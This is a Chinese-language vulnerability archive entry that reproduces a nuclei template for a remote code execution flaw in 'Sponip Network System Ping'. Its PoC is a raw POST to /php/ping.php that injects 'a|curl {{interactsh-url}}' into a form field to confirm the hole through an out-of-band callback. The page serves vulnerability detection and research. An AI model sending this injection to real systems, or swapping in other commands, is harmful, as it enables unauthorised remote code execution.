---
title: 'sponip-network-system-ping-rce: Sponip Network System Ping - Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: ''
product: sponip network system ping
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/sponip-network-system-ping-rce.yaml
biupoc_url: https://poc.biu.life/ti/J9rBi9bWOsvBIHpMFKkRDw5Tcf1YTzkM1QSET5yHOB2bNpbuZRVko7zLir_O6j8q__bG12e2IaFxF85UwS7bZ7Rw7wlfxx2N79aT-e9nFC3eAEoQaqsN7N0MFc3vAA
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/sponip-network-system-ping-rce.yaml
- https://github.com/projectdiscovery/nuclei-templates/commits?after=0b11fffa2b164ebc1a34b9f71252fd4dd86a5175+34
- https://github.com/WadQamar10/Templates/blob/main/sponip-network-system-ping-rce.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.8.2
---

# sponip-network-system-ping-rce: Sponip Network System Ping - Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/J9rBi9bWOsvBIHpMFKkRDw5Tcf1YTzkM1QSET5yHOB2bNpbuZRVko7zLir_O6j8q__bG12e2IaFxF85UwS7bZ7Rw7wlfxx2N79aT-e9nFC3eAEoQaqsN7N0MFc3vAA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：sponip network system ping
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Sponip Network System Ping is susceptible to remote code execution.

## PoC

```yaml
id: sponip-network-system-ping-rce

info:
  name: Sponip Network System Ping - Remote Code Execution
  author: pikpikcu
  severity: critical
  description: |
    Sponip Network System Ping is susceptible to remote code execution.
  reference:
    - https://mp.weixin.qq.com/s?__biz=Mzg3NDU2MTg0Ng==&mid=2247486018&idx=1&sn=d744907475a4ea9ebeb26338c735e3e9
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cwe-id: CWE-77
  metadata:
    max-request: 1
  tags: sponip,rce,oast,vuln

http:
  - raw:
      - |
        POST /php/ping.php HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        sondata[ip]=a|curl {{interactsh-url}}&jsondata[type]=1

    matchers-condition: and
    matchers:
      - type: word
        part: interactsh_protocol
        name: http
        words:
          - "http"

      - type: word
        part: interactsh_request
        words:
          - "User-Agent: curl"
# digest: 4b0a00483046022100b2d79a9950089ca7864ce1c06c4d5f29480d77dab97c95a7907106593f5ac0b1022100d4ca932e5ffbb985640d28ba6ceef33eebe66068719f34726a87890c6dedadb5:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_sponip-network-system-ping-rce-sponip-network-system-ping-remote-code-execution.yaml`](../../pocs/2025/2025_sponip-network-system-ping-rce-sponip-network-system-ping-remote-code-execution.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/sponip-network-system-ping-rce.yaml
- https://github.com/projectdiscovery/nuclei-templates/commits?after=0b11fffa2b164ebc1a34b9f71252fd4dd86a5175+34
- https://github.com/WadQamar10/Templates/blob/main/sponip-network-system-ping-rce.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.8.2
